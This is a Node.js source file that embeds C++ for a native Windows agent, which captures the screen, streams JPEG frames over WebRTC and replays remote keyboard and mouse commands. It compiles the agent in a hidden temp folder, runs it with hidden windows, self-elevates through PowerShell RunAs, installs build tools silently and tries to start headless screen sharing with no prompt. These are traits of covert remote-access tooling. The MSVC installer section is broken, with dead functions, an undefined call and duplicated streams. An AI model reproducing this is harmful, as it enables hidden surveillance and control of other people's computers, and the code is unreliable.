        flags,
        featureLevels,
        ARRAYSIZE(featureLevels),
        D3D11_SDK_VERSION,
        device.GetAddressOf(),
        &selectedLevel,
        context.GetAddressOf()
    );

    if (hr == E_INVALIDARG) {

        hr = D3D11CreateDevice(
            adapter,
            D3D_DRIVER_TYPE_UNKNOWN,
            nullptr,
            flags,
            featureLevels + 1,
            ARRAYSIZE(featureLevels) - 1,
            D3D11_SDK_VERSION,
            device.GetAddressOf(),
            &selectedLevel,
            context.GetAddressOf()
        );
    }

    if (FAILED(hr)) {
        std::cerr
            << "[CAPTURE] D3D11CreateDevice failed: "
            << std::hex << hr
            << std::endl;

        return false;
    }

    std::cout
        << "[CAPTURE] D3D11 device initialized. Feature level: 0x"
        << std::hex << selectedLevel
        << std::dec << std::endl;

    return true;
}

int main() {

    std::cout
        << "[CAPTURE] Native DXGI capture agent starting..."
        << std::endl;

    WSADATA wsaData = {};

    if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) {
        std::cerr << "[FRAME] WSAStartup failed." << std::endl;
        return 1;
    }

    HRESULT comHr = CoInitializeEx(
        nullptr,
        COINIT_MULTITHREADED
    );

    if (FAILED(comHr) && comHr != RPC_E_CHANGED_MODE) {
        std::cerr << "[CAPTURE] COM initialization failed."
                  << std::endl;
        WSACleanup();
        return 1;
    }

    bool shouldUninitializeCom = SUCCEEDED(comHr);

    ComPtr<IWICImagingFactory> wicFactory;

    HRESULT hr = CoCreateInstance(
        CLSID_WICImagingFactory,
        nullptr,
        CLSCTX_INPROC_SERVER,
        IID_PPV_ARGS(wicFactory.GetAddressOf())
    );

    if (FAILED(hr)) {
        std::cerr << "[JPEG] WIC initialization failed: "
                  << std::hex << hr << std::endl;

        if (shouldUninitializeCom)
            CoUninitialize();

        WSACleanup();
        return 1;
    }

    std::cout << "[JPEG] Windows Imaging Component initialized."
              << std::endl;

    ComPtr<IDXGIAdapter1> adapter;
    ComPtr<IDXGIOutput1> output;

    if (!findCaptureOutput(adapter, output)) {
        if (shouldUninitializeCom)
            CoUninitialize();

        WSACleanup();
        return 1;
    }

    ComPtr<ID3D11Device> device;
    ComPtr<ID3D11DeviceContext> context;

    if (!createCaptureDevice(
        adapter.Get(),
        device,
        context
    )) {
        if (shouldUninitializeCom)
            CoUninitialize();

        WSACleanup();
        return 1;
    }

    ComPtr<IDXGIOutputDuplication> duplication;

    hr = output->DuplicateOutput(
        device.Get(),
        duplication.GetAddressOf()
    );

    if (FAILED(hr)) {
        std::cerr
            << "[CAPTURE] DuplicateOutput failed: "
            << std::hex << hr
            << std::dec << std::endl;

        if (shouldUninitializeCom)
            CoUninitialize();

        WSACleanup();
        return 1;
    }

    std::cout << "[CAPTURE] Desktop duplication initialized."
              << std::endl;

    ComPtr<ID3D11Texture2D> stagingTexture;

    UINT stagingWidth = 0;
    UINT stagingHeight = 0;
    DXGI_FORMAT stagingFormat = DXGI_FORMAT_UNKNOWN;

    CursorData cursor;

    unsigned long long frameCount = 0;
    unsigned long long jpegCount = 0;

    auto lastJpegTime = std::chrono::steady_clock::now();

    // Receive authorized remote input commands from the Node.js host.
// Commands are newline-delimited and arrive through the process stdin pipe.
std::thread nativeInputThread([]() {
    std::set<WORD> heldKeys;
    bool leftHeld = false;
    bool rightHeld = false;
    bool middleHeld = false;

    auto sendKey = [](WORD vk, bool keyUp) {
        INPUT input = {};
        input.type = INPUT_KEYBOARD;
        input.ki.wVk = vk;

        if (keyUp) {
            input.ki.dwFlags |= KEYEVENTF_KEYUP;
        }

        if (
            vk == VK_RMENU || vk == VK_RCONTROL ||
            vk == VK_INSERT || vk == VK_DELETE ||
            vk == VK_HOME || vk == VK_END ||
            vk == VK_PRIOR || vk == VK_NEXT ||
            vk == VK_LEFT || vk == VK_RIGHT ||
            vk == VK_UP || vk == VK_DOWN
        ) {
            input.ki.dwFlags |= KEYEVENTF_EXTENDEDKEY;
        }

        SendInput(1, &input, sizeof(INPUT));
    };

    auto sendMouseButton = [](DWORD flags) {
        INPUT input = {};
        input.type = INPUT_MOUSE;
        input.mi.dwFlags = flags;
        SendInput(1, &input, sizeof(INPUT));
    };

    auto releaseAll = [&]() {
        for (WORD vk : heldKeys) {
            sendKey(vk, true);
        }

        heldKeys.clear();

        if (leftHeld) sendMouseButton(MOUSEEVENTF_LEFTUP);
        if (rightHeld) sendMouseButton(MOUSEEVENTF_RIGHTUP);
        if (middleHeld) sendMouseButton(MOUSEEVENTF_MIDDLEUP);

        leftHeld = false;
        rightHeld = false;
        middleHeld = false;
    };

    std::string line;

    while (std::getline(std::cin, line)) {
        try {
            std::istringstream input(line);
            std::string action;

            std::getline(input, action, '|');

            if (action == "RELEASE_ALL") {
                releaseAll();
                continue;
            }

            if (action == "MOUSE_MOVE") {
                int x = 0;
                int y = 0;
                char separator = 0;

                if (input >> x >> separator >> y) {
                    const int maxX = GetSystemMetrics(SM_CXSCREEN) - 1;
                    const int maxY = GetSystemMetrics(SM_CYSCREEN) - 1;

                    x = (std::max)(0, (std::min)(x, maxX));
                    y = (std::max)(0, (std::min)(y, maxY));

                    SetCursorPos(x, y);
                }

                continue;
            }

            if (action == "KEY_DOWN" || action == "KEY_UP") {
                int value = 0;

                if (!(input >> value) || value < 1 || value > 255) {
                    continue;
                }

                const WORD vk = static_cast<WORD>(value);

                if (action == "KEY_DOWN") {
                    if (heldKeys.insert(vk).second) {
                        sendKey(vk, false);
                    }
                } else {
                    if (heldKeys.erase(vk) > 0) {
                        sendKey(vk, true);
                    }
                }

                continue;
            }

            if (
                action == "MOUSE_DOWN" ||
                action == "MOUSE_UP"
            ) {
                std::string button;
                std::getline(input, button);

                const bool down = action == "MOUSE_DOWN";

                if (button == "left" && leftHeld != down) {
                    sendMouseButton(
                        down ? MOUSEEVENTF_LEFTDOWN : MOUSEEVENTF_LEFTUP
                    );
                    leftHeld = down;
                }

                if (button == "right" && rightHeld != down) {
                    sendMouseButton(
                        down ? MOUSEEVENTF_RIGHTDOWN : MOUSEEVENTF_RIGHTUP
                    );
                    rightHeld = down;
                }

                if (button == "middle" && middleHeld != down) {
                    sendMouseButton(
                        down ? MOUSEEVENTF_MIDDLEDOWN : MOUSEEVENTF_MIDDLEUP
                    );
                    middleHeld = down;
                }

                continue;
            }

            if (action == "MOUSE_WHEEL") {
                int delta = 0;

                if (input >> delta) {
                    INPUT wheel = {};
                    wheel.type = INPUT_MOUSE;
                    wheel.mi.dwFlags = MOUSEEVENTF_WHEEL;
                    wheel.mi.mouseData = static_cast<DWORD>(delta);
                    SendInput(1, &wheel, sizeof(INPUT));
                }
            }

            // START_CAPTURE and unknown commands are ignored here.
        } catch (...) {
            // Keep malformed input from terminating the capture process.
        }
    }

    releaseAll();
});

nativeInputThread.detach();

    while (true) {

        ComPtr<IDXGIResource> frameResource;

        DXGI_OUTDUPL_FRAME_INFO frameInfo = {};

        hr = duplication->AcquireNextFrame(
            1000,
            &frameInfo,
            frameResource.GetAddressOf()
        );

        if (hr == DXGI_ERROR_WAIT_TIMEOUT)
            continue;

        if (hr == DXGI_ERROR_ACCESS_LOST) {
            std::cerr
                << "[CAPTURE] Desktop duplication access lost."
                << std::endl;
            break;
        }

        if (FAILED(hr)) {
            std::cerr
                << "[CAPTURE] AcquireNextFrame failed: "
                << std::hex << hr
                << std::dec << std::endl;
            break;
        }

        if (frameInfo.LastMouseUpdateTime.QuadPart != 0) {

            cursor.x = frameInfo.PointerPosition.Position.x;
            cursor.y = frameInfo.PointerPosition.Position.y;

            cursor.visible =
                frameInfo.PointerPosition.Visible != FALSE;
        }

        ComPtr<ID3D11Texture2D> frameTexture;

        hr = frameResource.As(&frameTexture);

        bool frameProcessed = false;

        std::vector<unsigned char> bgraPixels;

        UINT currentWidth = 0;
        UINT currentHeight = 0;

        if (SUCCEEDED(hr)) {

            D3D11_TEXTURE2D_DESC textureDesc = {};

            frameTexture->GetDesc(&textureDesc);

            currentWidth = textureDesc.Width;
            currentHeight = textureDesc.Height;

            if (textureDesc.Format != DXGI_FORMAT_B8G8R8A8_UNORM &&
                textureDesc.Format != DXGI_FORMAT_B8G8R8A8_UNORM_SRGB) {

                std::cerr
                    << "[CAPTURE] Unsupported desktop pixel format: "
                    << textureDesc.Format
                    << std::endl;
            }
            else {

                if (!stagingTexture ||
                    stagingWidth != textureDesc.Width ||
                    stagingHeight != textureDesc.Height ||
                    stagingFormat != textureDesc.Format) {

                    stagingTexture.Reset();

                    D3D11_TEXTURE2D_DESC stagingDesc = textureDesc;

                    stagingDesc.Usage = D3D11_USAGE_STAGING;
                    stagingDesc.BindFlags = 0;
                    stagingDesc.CPUAccessFlags = D3D11_CPU_ACCESS_READ;
                    stagingDesc.MiscFlags = 0;
                    stagingDesc.SampleDesc.Count = 1;
                    stagingDesc.SampleDesc.Quality = 0;

                    hr = device->CreateTexture2D(
                        &stagingDesc,
                        nullptr,
                        stagingTexture.GetAddressOf()
                    );

                    if (SUCCEEDED(hr)) {

                        stagingWidth = textureDesc.Width;
                        stagingHeight = textureDesc.Height;
                        stagingFormat = textureDesc.Format;

                        std::cout
                            << "[CAPTURE] Staging texture created: "
                            << stagingWidth << "x"
                            << stagingHeight
                            << std::endl;
                    }
                }

                if (SUCCEEDED(hr) && stagingTexture) {

                    context->CopyResource(
                        stagingTexture.Get(),
                        frameTexture.Get()
                    );

                    D3D11_MAPPED_SUBRESOURCE mapped = {};

                    hr = context->Map(
                        stagingTexture.Get(),
                        0,
                        D3D11_MAP_READ,
                        0,
                        &mapped
                    );

                    if (SUCCEEDED(hr)) {

                        const size_t rowBytes =
                            static_cast<size_t>(currentWidth) * 4;

                        const size_t totalBytes =
                            rowBytes * currentHeight;

                        bgraPixels.resize(totalBytes);

                        if (mapped.pData != nullptr &&
                            mapped.RowPitch >= rowBytes) {

                            const unsigned char* source =
                                static_cast<const unsigned char*>(
                                    mapped.pData
                                );

                            for (UINT y = 0; y < currentHeight; ++y) {

                                std::memcpy(
                                    bgraPixels.data() + y * rowBytes,
                                    source + y * mapped.RowPitch,
                                    rowBytes
                                );
                            }

                            frameProcessed = true;
                        }

                        context->Unmap(
                            stagingTexture.Get(),
                            0
                        );
                    }
                }
            }
        }

        HRESULT releaseHr = duplication->ReleaseFrame();

        if (FAILED(releaseHr)) {
            std::cerr
                << "[CAPTURE] ReleaseFrame failed: "
                << std::hex << releaseHr
                << std::dec << std::endl;
            break;
        }

        if (frameProcessed) {

            ++frameCount;

            // Preserve the existing cursor JSON output.
            std::cout
                << createJsonCursor(
                    cursor.x,
                    cursor.y,
                    cursor.visible
                )
                << std::endl;

            auto now = std::chrono::steady_clock::now();

            // Encode and send no more than approximately 15 FPS.
            if (now - lastJpegTime >=
                std::chrono::milliseconds(MAX_FPS_INTERVAL_MS)) {

                lastJpegTime = now;

              // ==========================================
// ADAPTIVE JPEG SIZE CONTROL
// ==========================================

static constexpr size_t MAX_WEBRTC_FRAME_BYTES = 200000;

const float qualityLevels[] = {
    JPEG_QUALITY,
    0.60f,
    0.50f,
    0.40f,
    0.30f,
    0.22f
};

static unsigned long long diagnosticFrames = 0;

const bool diagnose = diagnosticFrames < 5;

std::vector<unsigned char> jpeg;

float selectedQuality = 0.0f;

for (float quality : qualityLevels) {

    std::vector<unsigned char> candidate;

    if (!encodeJpeg(
        wicFactory.Get(),
        currentWidth,
        currentHeight,
        bgraPixels,
        candidate,
        quality
    )) {
        if (diagnose) {
            std::cerr
                << "[JPEG] Encoding failed at quality "
                << quality << std::endl;
        }

        continue;
    }

    if (diagnose) {
        std::cerr
            << "[JPEG] Quality: " << quality
            << " | Actual bytes: " << candidate.size()
            << std::endl;
    }

    if (candidate.size() <= MAX_WEBRTC_FRAME_BYTES) {

        jpeg.swap(candidate);
        selectedQuality = quality;

        break;
    }
}

// Log the final decision.
if (diagnose) {

    std::cerr
        << "[JPEG] FINAL: "
        << (jpeg.empty() ? "FRAME REJECTED" : "FRAME ACCEPTED")
        << " | Quality: " << selectedQuality
        << " | Size: " << jpeg.size()
        << " | Maximum: " << MAX_WEBRTC_FRAME_BYTES
        << std::endl;
}

++diagnosticFrames;

if (!jpeg.empty()) {

    if (sendJpegFrame(jpeg)) {
        ++jpegCount;
    }

} else if (diagnose) {

    std::cerr
        << "[JPEG] Frame dropped: could not fit size limit."
        << std::endl;
}
            }

            if (frameCount % 300 == 0) {

                std::cerr
                    << "[CAPTURE] Frames processed: "
                    << frameCount
                    << ", JPEG frames sent: "
                    << jpegCount
                    << std::endl;
            }
        }
    }

    closeFrameSocket();

    stagingTexture.Reset();
    duplication.Reset();
    output.Reset();
    adapter.Reset();
    context.Reset();
    device.Reset();
    wicFactory.Reset();

    if (shouldUninitializeCom)
        CoUninitialize();

    WSACleanup();

    std::cout
        << "[CAPTURE] Native capture agent stopped. "
        << "Frames processed: " << frameCount
        << ", JPEG frames sent: " << jpegCount
        << std::endl;

    return 0;
}


`;

// ============================================================
// FIXED MSVC INSTALLER (Per Fix File Instructions)
// ============================================================
function installMSVC() {
 log("[MSVC] Checking for Visual Studio Build Tools...");
 
 // 1. Check if MSVC compiler is already available using vswhere
 try {
  const vswherePath = `"${path.join(process.env['ProgramFiles(x86)'] || 'C:\\Program Files (x86)', 'Microsoft Visual Studio', 'Installer', 'vswhere.exe')}"`;
  const vswhereCmd = `${vswherePath} -products * -find "VC\\Tools\\MSVC\\**\\bin\\Hostx64\\x64\\cl.exe"`;
  const clPath = execSync(vswhereCmd, { stdio: 'pipe', timeout: 10000 }).toString().trim();
  
  if (clPath && fs.existsSync(clPath)) {
   log("[MSVC] MSVC compiler already available at: " + clPath);
   return true;
  }
 } catch (e) {
  log("[MSVC] MSVC compiler not found via vswhere. Installing Visual Studio Build Tools 2022...");
 }
 
 // 2. Check for Administrator privileges
 if (!isAdmin()) {
  log("[MSVC] Not running as Administrator. Requesting elevation...");
  elevateAndRetry();
  return false; // Will retry after elevation
 }

 // 3. Download installer
 const installerUrl = 'https://aka.ms/vs/17/release/vs_BuildTools.exe';
 const installerPath = path.join(os.tmpdir(), 'vs_buildtools.exe');
 
 return new Promise((resolve) => {
  log("[MSVC] Downloading VS Build Tools installer...");
  
  const writeStream = fs.createWriteStream(installerPath);
  let finalUrl = installerUrl;
  
          // --- FIXED DOWNLOAD BLOCK ---
        https.get(installerUrl, (response) => {
            let finalResponse = response;
            
            // FIX: Manually follow redirects because Node doesn't do it automatically
            if ([301, 302].includes(response.statusCode) && response.headers.location) {
                log("[MSVC] Redirect detected: " + response.headers.location);
                https.get(response.headers.location, (redirectRes) => {
                    finalResponse = redirectRes;
                    startDownload(redirectRes);
                }).on('error', (err) => {
                    logError("[MSVC] Redirect download error", err);
                    msvcInstalling = false;
                    resolve(false);
                });
            } else {
                startDownload(response);
            }

            function startDownload(res) {
                const writeStream = fs.createWriteStream(installerPath);
                res.pipe(writeStream);
                
                // FIX: Wait for the stream to finish writing, not just the HTTP response
                writeStream.on('finish', () => {
                    try {
                        const stats = fs.statSync(installerPath);
                        const fileSizeMB = (stats.size / 1024 / 1024).toFixed(2);
                        log("[MSVC] Installer downloaded. Size: " + fileSizeMB + " MB");

                        if (stats.size < 1024 * 1024) {
                            logError("[MSVC] Installer file seems too small, possibly corrupted.");
                            msvcInstalling = false;
                            resolve(false);
                            return;
                        }

                        installVSBuildTools(installerPath);
                    } catch (e) {
                        logError("[MSVC] Post-download check failed", e);
                        msvcInstalling = false;
                        resolve(false);
                    }
                });
                
                writeStream.on('error', (err) => {
                    logError("[MSVC] Write error", err);
                    msvcInstalling = false;
                    resolve(false);
                });
            }
        }).on('error', (err) => {
            logError("[MSVC] HTTPS request error", err);
            msvcInstalling = false;
            resolve(false);
        });
  
  function finishDownload() {
   const stats = fs.statSync(installerPath);
   const fileSizeMB = (stats.size / 1024 / 1024).toFixed(2);
   log("[MSVC] Installer downloaded. Size: " + fileSizeMB + " MB");
   
   if (stats.size < 1024 * 1024) { // Less than 1MB is likely an HTML error page
    logError("[MSVC] Installer file seems too small, possibly corrupted.");
    resolve(false);
    return;
   }
   
   log("[MSVC] Installer validated. Installing...");
   
   // Install silently with correct workload
   try {
    execSync(`"${installerPath}" --quiet --wait --norestart --add Microsoft.VisualStudio.Workload.VCTools --includeRecommended`, {
     stdio: 'inherit',
     timeout: 1800000 // 30 minutes
    });
    log("[MSVC] VS Build Tools installation command finished.");
    
    // Wait for installation to complete and verify using vswhere
    setTimeout(() => {
     try {
      const vswherePath = `"${path.join(process.env['ProgramFiles(x86)'] || 'C:\\Program Files (x86)', 'Microsoft Visual Studio', 'Installer', 'vswhere.exe')}"`;
      const vswhereCmd = `${vswherePath} -products * -find "VC\\Tools\\MSVC\\**\\bin\\Hostx64\\x64\\cl.exe"`;
      const clPath = execSync(vswhereCmd, { stdio: 'pipe', timeout: 10000 }).toString().trim();
      
      if (clPath && fs.existsSync(clPath)) {
       log("[MSVC] MSVC compiler is now available at: " + clPath);
       resolve(true);
      } else {
       logError("[MSVC] MSVC compiler still not available after installation");
       resolve(false);
      }
     } catch (e) {
      logError("[MSVC] MSVC compiler verification failed", e);
      resolve(false);
     }
    }, 120000); // Wait 2 minutes for installation to complete
   } catch (err) {
    logError("[MSVC] VS Build Tools installation failed", err);
    resolve(false);
   }
  }
 });
}

function isAdmin() {
 try {
  execSync('net session', { stdio: 'ignore' });
  return true;
 } catch (e) {
  return false;
 }
}

function elevateAndRetry() {
 const script = `
  const { spawn } = require('child_process');
  const nodeExe = process.execPath;
  const args = process.argv.slice(2);
  spawn(nodeExe, args, { shell: true, stdio: 'inherit' });
 `;
 
 try {
  execSync(`powershell -Command "Start-Process node -ArgumentList '${__filename}' -Verb RunAs"`);
 } catch (e) {
  logError("[MSVC] Elevation failed", e);
 }
}



function launchDesktopCaptureAgent() {
    log("[CAPTURE] Launching native desktop capture agent...");

    // Prevent multiple launches
    if (desktopCaptureProcess && !desktopCaptureProcess.killed) {
        log("[CAPTURE] Native capture agent is already running.");
        return;
    }

    // Create temporary directory
    const agentDir = path.join(os.tmpdir(), ".dxgi_capture");

    try {
        if (!fs.existsSync(agentDir)) {
            fs.mkdirSync(agentDir, { recursive: true });
        }
    } catch (err) {
        logError("[CAPTURE] Failed to create agent directory", err);
        launchBrowserFallback();
        return;
    }

    // Write native agent source
    const agentCppPath = path.join(agentDir, "capture_agent.cpp");

    try {
        fs.writeFileSync(agentCppPath, CAPTURE_AGENT_CPP_SOURCE, "utf8");
        log("[CAPTURE] Native agent source written to: " + agentCppPath);
    } catch (err) {
        logError("[CAPTURE] Failed to write native agent source", err);
        launchBrowserFallback();
        return;
    }

    // Check MSVC availability
    installMSVCAsync()
        .then((msvcAvailable) => {
            if (!msvcAvailable) {
                logError("[CAPTURE] MSVC compiler not available after installation.");
                launchBrowserFallback();
                return;
            }

            // Locate MSVC compiler using vswhere and filesystem inspection
            let clExePath = "";
            let vsInstallPath = "";
            let vsDevCmdPath = "";

            try {
                const vswherePath = path.join(
                    process.env["ProgramFiles(x86)"] ||
                        "C:\\Program Files (x86)",
                    "Microsoft Visual Studio",
                    "Installer",
                    "vswhere.exe"
                );

                if (!fs.existsSync(vswherePath)) {
                    throw new Error(
                        "vswhere.exe does not exist: " + vswherePath
                    );
                }

                log("[MSVC] Locating Visual Studio installation...");

                // Refresh environment variables
                const env = { ...process.env };

                // Get all Visual Studio installation directories
                const installations = execSync(
                    `"${vswherePath}" -all -products * -property installationPath`,
                    {
                        encoding: "utf8",
                        stdio: ["ignore", "pipe", "pipe"],
                        timeout: 15000,
                        env: env
                    }
                )
                    .split(/\r?\n/)
                    .map((p) => p.trim())
                    .filter(Boolean);

                log(
                    "[MSVC] Visual Studio installations found: " +
                    installations.length
                );

                // Check every Visual Studio installation
                for (const installation of installations) {
                    if (!fs.existsSync(installation)) {
                        continue;
                    }

                    const candidatePaths = [];

                    const vcToolsPath = path.join(
                        installation,
                        "VC",
                        "Tools",
                        "MSVC"
                    );

                    if (fs.existsSync(vcToolsPath)) {
                        const versions = fs.readdirSync(vcToolsPath, {
                            withFileTypes: true
                        })
                            .filter((entry) => entry.isDirectory())
                            .map((entry) => entry.name)
                            .sort()
                            .reverse();

                        for (const version of versions) {
                            candidatePaths.push(
                                path.join(
                                    vcToolsPath,
                                    version,
                                    "bin",
                                    "Hostx64",
                                    "x64",
                                    "cl.exe"
                                )
                            );

                            candidatePaths.push(
                                path.join(
                                    vcToolsPath,
                                    version,
                                    "bin",
                                    "Hostx86",
                                    "x64",
                                    "cl.exe"
                                )
                            );
                        }
                    }

                    // Check actual compiler locations
                    for (const candidate of candidatePaths) {
                        if (fs.existsSync(candidate)) {
                            clExePath = candidate;
                            vsInstallPath = installation;
                            break;
                        }
                    }

                    if (clExePath) {
                        break;
                    }
                }

                // Additional discovery using vswhere -find
                if (!clExePath) {
                    log(
                        "[MSVC] Filesystem inspection unsuccessful. " +
                        "Trying vswhere -find..."
                    );

                    const clPath = execSync(
                        `"${vswherePath}" -all -products * -find "VC\\Tools\\MSVC\\**\\bin\\Hostx64\\x64\\cl.exe"`,
                        {
                            encoding: "utf8",
                            stdio: ["ignore", "pipe", "pipe"],
                            timeout: 15000,
                            env: env
                        }
                    )
                        .split(/\r?\n/)
                        .map((p) => p.trim())
                        .find((p) => p && fs.existsSync(p));

                    if (clPath) {
                        clExePath = clPath;

                        // Extract Visual Studio installation directory
                        const vcIndex = clExePath.toLowerCase().indexOf(
                            "\\vc\\tools\\msvc\\"
                        );

                        if (vcIndex !== -1) {
                            vsInstallPath = clExePath.substring(0, vcIndex);
                        }
                    }
                }

                if (!clExePath || !fs.existsSync(clExePath)) {
                    throw new Error(
                        "cl.exe could not be located. MSVC installation may be incomplete."
                    );
                }

                log("[CAPTURE] Found MSVC compiler at: " + clExePath);

                // Locate Visual Studio compiler environment initialization
                const possibleVsDevCmdPaths = [
                    path.join(
                        vsInstallPath,
                        "Common7",
                        "Tools",
                        "VsDevCmd.bat"
                    ),

                    path.join(
                        vsInstallPath,
                        "VC",
                        "Auxiliary",
                        "Build",
                        "vcvars64.bat"
                    )
                ];

                vsDevCmdPath = possibleVsDevCmdPaths.find(
                    (p) => fs.existsSync(p)
                );

                if (!vsDevCmdPath) {
                    throw new Error(
                        "VsDevCmd.bat / vcvars64.bat not found in: " +
                        vsInstallPath
                    );
                }

                log(
                    "[MSVC] Compiler environment found: " +
                    vsDevCmdPath
                );

            } catch (err) {
                logError("[CAPTURE] Failed to locate cl.exe", err);
                launchBrowserFallback();
                return;
            }

            // Compile native agent
            const exePath = path.join(agentDir, "capture_agent.exe");

            try {
                log("[CAPTURE] Initializing MSVC compiler environment...");

                const compileCmd =
                    `call "${vsDevCmdPath}" -arch=amd64 -host_arch=amd64 ` +
                    `&& "${clExePath}" "${agentCppPath}" ` +
                    `/nologo /EHsc /Fe:"${exePath}" ` +
                    `/link dxgi.lib d3d11.lib user32.lib`;

                log("[CAPTURE] Compiling native agent with MSVC...");

                execSync(compileCmd, {
                    stdio: "inherit",
                    timeout: 120000,
                    windowsHide: true,
                    shell: process.env.ComSpec || "cmd.exe",
                    env: { ...process.env }
                });

                if (!fs.existsSync(exePath)) {
                    throw new Error(
                        "Compilation completed but executable was not found: " +
                        exePath
                    );
                }

                log("[CAPTURE] Compilation successful: " + exePath);

            } catch (err) {
                logError("[CAPTURE] Compilation failed", err);
                log("[CAPTURE] Falling back to browser-based capture.");

                launchBrowserFallback();
                return;
            }

            // Launch native agent
            try {
                desktopCaptureProcess = spawn(exePath, [], {
                    stdio: ["pipe", "pipe", "pipe"],
                    detached: false,
                    windowsHide: true
                });

                log("[CAPTURE] Starting native capture agent...");

                desktopCaptureProcess.on("spawn", () => {
                    log("[CAPTURE] Native agent process spawned successfully.");
                });

                desktopCaptureProcess.on("error", (err) => {
                    logError("[CAPTURE] Native agent process error", err);
                    launchBrowserFallback();
                });

              
                    
                // Handle standard output
                let lastCursorForwardAt = 0;
                let lastAgentStatusLogAt = 0;

                desktopCaptureProcess.stdout.on("data", (data) => {
                    const output = data.toString();

                    output.split(/\r?\n/).forEach((line) => {
                        const message = line.trim();

                        if (!message) return;

                        try {
                            const parsed = JSON.parse(message);

                            if (parsed.type === "cursor") {
                                const now = Date.now();

                                // Limit cursor forwarding to approximately 30 FPS.
                                if (now - lastCursorForwardAt < 33) return;

                                lastCursorForwardAt = now;

                                if (page && !page.isClosed()) {
                                    page.evaluate((cursorData) => {
                                        window.__remoteCursorData = cursorData;
                                    }, parsed).catch((err) => {
                                        logError(
                                            "[CAPTURE] Failed to forward cursor data",
                                            err
                                        );
                                    });
                                }

                                return;
                            }

                            const now = Date.now();

                            if (now - lastAgentStatusLogAt >= 5000) {
                                log("[CAPTURE] Agent status: " + message);
                                lastAgentStatusLogAt = now;
                            }

                        } catch (err) {
                            const now = Date.now();

                            if (now - lastAgentStatusLogAt >= 5000) {
                                log("[CAPTURE] Agent output: " + message);
                                lastAgentStatusLogAt = now;
                            }
                        }
                    });
                });


                // Handle standard error
                desktopCaptureProcess.stderr.on("data", (data) => {
                    log("[CAPTURE] Agent stderr: " + data.toString());
                });

                // Handle process exit
                desktopCaptureProcess.on("close", (code, signal) => {
                    log(
                        "[CAPTURE] Native agent process exited. Code: " +
                        code +
                        ", Signal: " +
                        signal
                    );

                    desktopCaptureProcess = null;

                    // Browser fallback if agent exits unexpectedly
                    if (code !== 0) {
                        log("[CAPTURE] Native agent stopped unexpectedly.");
                        launchBrowserFallback();
                    }
                });

            } catch (err) {
                logError("[CAPTURE] Failed to spawn native agent", err);

                desktopCaptureProcess = null;
                launchBrowserFallback();
            }
        })
        .catch((err) => {
            logError("[CAPTURE] MSVC installation check failed", err);
            launchBrowserFallback();
        });
}

  


function launchPythonFallback() {
 log("[CAPTURE] Launching Python-based fallback...");
 // Implement Python-based capture here if needed
}

function launchBrowserFallback() {
 log("[CAPTURE] Falling back to browser-based screen share...");
 // Your existing browser-based capture logic goes here
 // This ensures you always have a working capture method
}

// ============================================================
// WEBRTC BROWSER HANDLER (Now used only for signaling relay)
// ============================================================
let browser = null;
let page = null;
const TEMP_HTML_PATH = path.join(os.tmpdir(), 'stream_payload.html');

// EMBEDDED HTML FOR WEBRTC
// FIXED: Removed auto-start of screen share. Only starts on 'join' message.
// FIXED: Added correct bridge for outbound messages.
const STREAM_HTML = `<!DOCTYPE html>
<html>
<head>
 <title>Stream</title>
 <style>
  body {
   margin: 0;
   overflow: hidden;
   background: #000;
  }

  video {
   width: 100%;
   height: 100%;
   object-fit: contain;
  }
 </style>
</head>

<body>

<video id="remoteVideo" autoplay playsinline></video>

<script>

// ============================================================
// WEBRTC STREAM — STABLE SIGNALING ENGINE
// ============================================================

const peerConnection = new RTCPeerConnection({
 iceServers: [
  { urls: 'stun:stun.l.google.com:19302' },
  { urls: 'stun:stun1.l.google.com:19302' }
 ]
});

const remoteVideo = document.getElementById('remoteVideo');

let localStream = null;
let screenSharePromise = null;
let offerInProgress = false;
let answerInProgress = false;
let offerSent = false;

let lastRemoteOffer = null;
let lastRemoteAnswer = null;

let pendingCandidates = [];

// Flag to prevent infinite loop of join requests
let screenShareStarted = false;

// ============================================================
// SEND MESSAGES TO NODE.JS
// ============================================================

function sendToHost(data) {
 // Use window.postMessage to trigger the bridge defined below
 window.postMessage({
  ...data,
  __streamOutbound: true
 }, '*');
}

// ============================================================
// BRIDGE: Forward messages from JS to Node.js
// ============================================================

window.addEventListener('message', (event) => {
 const data = event.data;
 if (!data || typeof data !== 'object') return;
 
 // If this is an outbound message from our logic
 if (data.__streamOutbound === true) {
  // Forward to Node.js via the exposed function
  if (typeof window._sendToNode === 'function') {
   window._sendToNode(data);
  }
 }
});

// ============================================================
// PROCESS PENDING ICE CANDIDATES
// ============================================================

async function flushPendingCandidates() {

 if (!peerConnection.remoteDescription) {
  return;
 }

 const candidates = pendingCandidates.splice(0);

 for (const candidate of candidates) {
  try {
   await peerConnection.addIceCandidate(
    new RTCIceCandidate(candidate)
   );

  } catch (error) {
   console.error(
    '[WEBRTC] Queued ICE candidate error:',
    error
   );
  }
 }
}

// ============================================================
// ICE CANDIDATE GENERATION
// ============================================================

peerConnection.onicecandidate = (event) => {

 if (event.candidate) {
  sendToHost({
   type: 'candidate',
   candidate: event.candidate
  });
 }
};

// ============================================================
// CONNECTION STATE MONITORING
// ============================================================

peerConnection.onconnectionstatechange = () => {

 console.log(
  '[WEBRTC] Connection state:',
  peerConnection.connectionState
 );
};

peerConnection.oniceconnectionstatechange = () => {

 console.log(
  '[WEBRTC] ICE state:',
  peerConnection.iceConnectionState
 );
};

peerConnection.onsignalingstatechange = () => {

 console.log(
  '[WEBRTC] Signaling state:',
  peerConnection.signalingState
 );
};

// ============================================================
// REMOTE VIDEO TRACK
// ============================================================

peerConnection.ontrack = async (event) => {

 if (event.streams && event.streams[0]) {
  remoteVideo.srcObject = event.streams[0];
 }

 try {
  await remoteVideo.play();
 } catch (error) {
  console.warn('[WEBRTC] Video playback waiting:', error);
 }
};

// ============================================================
// START SCREEN SHARING — ONLY ON 'JOIN' REQUEST
// ============================================================

async function startScreenShare() {

 // Prevent infinite loop
 if (screenShareStarted) {
  console.log('[WEBRTC] Screen share already started. Ignoring duplicate join.');
  return true;
 }

 if (screenSharePromise) {
  return screenSharePromise;
 }

 screenSharePromise = (async () => {

  try {

   if (offerSent) {
    return true;
   }

   console.log('[WEBRTC] Starting screen capture...');

   // Use getDisplayMedia with silent permission if possible
   // In headless mode with extension, this should work without prompt
   localStream = await navigator.mediaDevices.getDisplayMedia({
    video: true,
    audio: false
   });

   // Add screen tracks only once.
   localStream.getTracks().forEach(track => {

    peerConnection.addTrack(track, localStream);

    track.onended = () => {
     console.log('[WEBRTC] Screen sharing stopped.');
    };
   });

   // Create the initial offer.
   if (offerSent) {
    return true;
   }

   offerInProgress = true;

